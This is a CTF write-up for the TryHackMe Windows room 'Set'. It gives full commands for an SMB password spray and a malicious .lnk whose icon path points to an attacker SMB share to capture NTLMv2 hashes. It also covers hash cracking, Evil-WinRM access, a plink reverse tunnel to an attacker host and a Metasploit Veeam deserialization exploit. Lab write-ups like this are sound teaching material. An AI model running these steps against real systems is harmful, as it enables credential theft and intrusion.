---
tags:
  - CTF
  - TryHackMe
  - writeup
  - active-directory
  - deserialization
  - evil-winrm
  - lnk
  - ntlmv2
  - plink
  - port-forwarding
  - privesc
  - responder
  - smb
  - veeam
  - windcorp
  - windows
  - lnk-hash-capture
  - veeam-deserialization
difficulty: Hard
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{4c66e2b8d4c45a65e6a7d0c7ad4a5d7ff245dc14}
---

# Set — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Hard
- **Category:** Windows / Active Directory / SMB / LNK Hash Capture / Veeam Deserialization
- **Link:** https://tryhackme.com/r/room/set
- **Creators:** @4nqr34z and @theart42
- **Series:** Windcorp (sequel)
- **Hosts Entry:** `set.windcorp.thm`
- **Note:** Premium members only

---

## Summary

Windows box in the Windcorp corporate environment. An HTTPS site exposes a `users.xml` file with employee email addresses. Extracting usernames and brute-forcing SMB with CrackMapExec yields credentials for `myrtleowe`. The `Files` SMB share contains flag 1 and accepts uploads with a note that files will be "reviewed." A malicious `.lnk` file with an icon path pointing to the attacker's SMB server is uploaded. When an automated process (simulating a user) opens the folder, it triggers an outbound SMB authentication attempt captured by Responder, leaking `MichelleWat`'s NTLMv2 hash. Cracking the hash with John gives credentials for Evil-WinRM access and flag 2. Privilege escalation exploits a local Veeam ONE Agent service on port 2805 vulnerable to .NET deserialization, accessed via plink port forwarding, yielding SYSTEM and flag 3.

---

## Flags

| Question | Answer |
|----------|--------|
| Flag 1 | `THM{4c66e2b8d4c45a65e6a7d0c7ad4a5d7ff245dc14}` |
| Flag 2 | `THM{690798b1780964f5f51cebd854da5a2ea236ebb5}` |
| Flag 3 | `THM{934f7faaadab3b040edab8214789114c9d3049dd}` |

---

## Enumeration

### Port Scan

```bash
nmap -p- -sC -sV set.windcorp.thm
```

```
135/tcp   open  msrpc         Microsoft Windows RPC
443/tcp   open  ssl/http      Microsoft HTTPAPI httpd 2.0
445/tcp   open  microsoft-ds
5985/tcp  open  wsman         (WinRM)
49666/tcp open  msrpc
```

SSL certificate reveals `set.windcorp.thm` and `seth.windcorp.thm` as subject alternative names.

### HTTPS -- User Enumeration

The site at `https://set.windcorp.thm` is a corporate website. Source code and directory enumeration reveal asset directories:

```bash
gobuster dir -u https://set.windcorp.thm -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -k
gobuster dir -u https://set.windcorp.thm/assets -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -k
```

A hidden testimonials section in the source code references usernames. More importantly, a `users.xml` file is accessible:

```
https://set.windcorp.thm/assets/data/users.xml
```

### Extracting Usernames

```bash
curl -k https://set.windcorp.thm/assets/data/users.xml -o users.xml
xmllint --xpath "//row/email" users.xml | sed -e 's/<email>//g' | sed -e 's/<\/email>//g' | sed -e 's/@windcorp.thm//g' > users.txt
```

This produces a clean list of usernames for brute-forcing.

---

## Flag 1 -- SMB Brute-Force

### CrackMapExec Password Spray

```bash
crackmapexec smb set.windcorp.thm -u users.txt -p /usr/share/wordlists/rockyou.txt
```

Valid credentials found: `myrtleowe:Passw@rd`

### SMB Share Enumeration

```bash
smbclient -L \\\\set.windcorp.thm -U myrtleowe
```

The `Files` share is accessible. It contains `Info.txt` (flag 1) and accepts file uploads with a note indicating uploaded files will be reviewed by staff.

```bash
smbclient \\\\set.windcorp.thm\\Files -U myrtleowe
smb: \> get Info.txt
```

**Flag 1:** `THM{4c66e2b8d4c45a65e6a7d0c7ad4a5d7ff245dc14}`

---

## Flag 2 -- LNK File Hash Capture + Evil-WinRM

### The LNK Icon Path Attack

When Windows Explorer opens a folder containing a `.lnk` shortcut file, it automatically resolves the icon path. If the icon path points to a remote SMB server (e.g., `\\ATTACKER_IP\share`), Windows sends an NTLMv2 authentication attempt to that server. **The user doesn't need to click the file.** Simply viewing the folder is enough.

> [!important] No Click Required
> Windows resolves LNK icon paths automatically when the folder is opened in Explorer. The victim never needs to click the file -- just browsing to the folder triggers the outbound SMB authentication.

### Creating the Malicious LNK

Using [mslink](http://www.mamachine.org/mslink/index.en.html):

```bash
./mslink_v1.3.sh -l notimportant -n shortcut -i \\\\<ATTACKER_IP>\\share -o shortcut.lnk
zip myfile.zip shortcut.lnk
```

### Start Responder

```bash
responder -I tun0
```

### Upload to SMB Share

```bash
smbclient \\\\set.windcorp.thm\\Files -U myrtleowe
smb: \> put myfile.zip
```

Wait for the automated review process to open the folder. Responder captures the NTLMv2 hash:

```
[SMB] NTLMv2-SSP Username : SET\MichelleWat
[SMB] NTLMv2-SSP Hash     : MichelleWat::SET:...
```

### Crack the Hash

```bash
john MichelleWat.hash --wordlist=/usr/share/wordlists/rockyou.txt
# !!!MICKEYmouse
```

### Evil-WinRM Access

```bash
evil-winrm -i set.windcorp.thm -u MichelleWat -p '!!!MICKEYmouse'
```

```
*Evil-WinRM* PS C:\Users\MichelleWat\Desktop> cat Flag2.txt
Flag2: THM{690798b1780964f5f51cebd854da5a2ea236ebb5}
```

---

## Flag 3 -- Veeam ONE Agent Deserialization (Privesc to SYSTEM)

### Internal Service Discovery

```powershell
netstat -ano | findstr LISTENING
```

Port 2805 is listening locally, not visible from outside. Process enumeration reveals it belongs to the Veeam ONE Agent service.

### Version Check

```powershell
Get-ChildItem -Path "C:\Program Files\Veeam" -Recurse -Filter "*.exe" | Get-Item | Select-Object VersionInfo
```

The version is vulnerable to .NET deserialization (CVE-2020-10914 / CVE-2020-10915, referenced in [Veeam KB3144](https://www.veeam.com/kb3144)).

### Port Forwarding with Plink

Upload `plink.exe` (from PuTTY tools) to the target:

```powershell
Invoke-WebRequest -Uri http://<ATTACKER_IP>/plink.exe -OutFile C:\Users\MichelleWat\plink.exe
```

Forward port 2805 to the attacker:

```powershell
.\plink.exe -R 2805:127.0.0.1:2805 <ATTACKER_USER>@<ATTACKER_IP> -pw <ATTACKER_PASS>
```

> [!warning] Plink Version Matters
> Use a recent version of plink.exe. Older versions may fail with modern SSH configurations. Download from the official PuTTY releases page.

### Exploitation

Use the Metasploit module for Veeam ONE Agent deserialization:

```
use exploit/windows/misc/veeam_one_agent_deserialization
set RHOSTS 127.0.0.1
set RPORT 2805
set LHOST <ATTACKER_IP>
run
```

> [!warning] Exploit Stability
> This exploit can be finicky. Try different targets and advanced options. Some writeups report needing multiple attempts or alternative payloads.

After successful exploitation:

```
C:\Windows\system32> whoami
nt authority\system
```

**Flag 3:** Located on the Administrator's desktop.

```
type C:\Users\Administrator\Desktop\Flag3.txt
THM{934f7faaadab3b040edab8214789114c9d3049dd}
```

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| SMB anonymous access | Credentials required for all shares |
| Evil-WinRM with myrtleowe | Account doesn't have WinRM access |
| Direct access to port 2805 from outside | Port only listens on localhost |
| Standard SSH tunneling for port forward | May fail on this box; plink.exe works reliably |
| Clicking the LNK file manually | Not needed; Windows resolves icon paths automatically on folder view |

---

## Bad Habits This Room Catches

> [!danger] **Check `/assets/data/`, `/api/`, and XML/JSON Files for User Lists**
> The `users.xml` file at `/assets/data/users.xml` contains every employee email address. Most beginners run gobuster for `.php` and `.html` files but skip data files that frontend frameworks consume. Modern web apps frequently expose user lists, configuration, and API responses in `/assets/`, `/data/`, `/api/`, and `/static/` directories. Add `-x xml,json,txt` to your gobuster runs.

> [!danger] **`netstat -ano | findstr LISTENING` — Enumerate Local Windows Services**
> The Veeam ONE Agent on port 2805 is only listening locally — invisible from outside. Without checking internal listeners after getting a shell, you'd never find the privesc path. This is the Windows equivalent of `ss -tlnp` on Linux. Local-only services are almost always worth investigating because they weren't hardened for external access.

---

## Don't Walk Into This

> [!warning] **Assuming LNK Files Require a Click**
> The instinct is "I need the victim to click my malicious file." But Windows resolves LNK icon paths automatically when Explorer opens the containing folder — no click required. If you upload a `.lnk` with an icon pointing to your SMB server and someone browses to that folder, you capture their NTLMv2 hash. Understanding this distinction (view vs. click) changes your social engineering approach entirely.

> [!warning] **Trying Evil-WinRM with the First Credential Set**
> `myrtleowe:Passw@rd` gives SMB access but not WinRM. The instinct is "I have creds, let me get a shell." But not every user has WinRM privileges (Remote Management Users group). The hash capture → crack → Evil-WinRM chain with MichelleWat is the intended path. Always check which protocols and groups a user's credentials actually grant access to.

---

## Key Lessons

> [!tip] XML User Enumeration
> Web applications often expose user data in XML/JSON files used by frontend frameworks. Always check `/assets/data/`, `/api/`, and similar paths for user lists and email addresses.

> [!tip] LNK Icon Path Hash Capture
> A `.lnk` file with an icon path pointing to an attacker's SMB server triggers automatic NTLM authentication when the folder is viewed in Explorer. The victim doesn't need to click anything. Combined with Responder, this captures NTLMv2 hashes silently.

> [!note] mslink for LNK Creation
> The `mslink` bash script creates Windows `.lnk` files from Linux. The `-i` flag sets the icon path to an attacker-controlled UNC path. Wrap the LNK in a ZIP before uploading since some share configurations handle ZIP extraction automatically.

> [!tip] Veeam ONE Agent Deserialization
> Veeam ONE Agent versions prior to KB3144 are vulnerable to .NET deserialization on port 2805. The service typically runs as SYSTEM, making it a direct privesc vector when accessible.

> [!note] NTLMv2 vs NTLM Hashes
> NTLMv2 hashes captured by Responder are challenge-response hashes (hashcat `-m 5600`), not the same as NTLM hashes from SAM/LSASS. They require the original password to be in your wordlist -- no pass-the-hash possible.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Known CVE exploitation** — CVE-2020-10915, CVE-2020-10914 demonstrates the importance of patching known vulnerabilities promptly.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

## Tools Used

- `nmap`, `gobuster`
- `curl`, `xmllint` (username extraction from XML)
- `crackmapexec` (SMB password spraying)
- `smbclient` (share access + file upload)
- [mslink](http://www.mamachine.org/mslink/index.en.html) (LNK file creation)
- `responder` (NTLMv2 hash capture)
- `john` (hash cracking)
- `evil-winrm` (Windows remote shell)
- `plink.exe` (port forwarding)
- Metasploit `veeam_one_agent_deserialization` (privesc)

---

## Tags

#ctf #thm #tryhackme #windows #active-directory #smb #ntlmv2 #responder #lnk #evil-winrm #veeam #deserialization #port-forwarding #plink #privesc #windcorp

---

*TryHackMe — Set | Pwned*
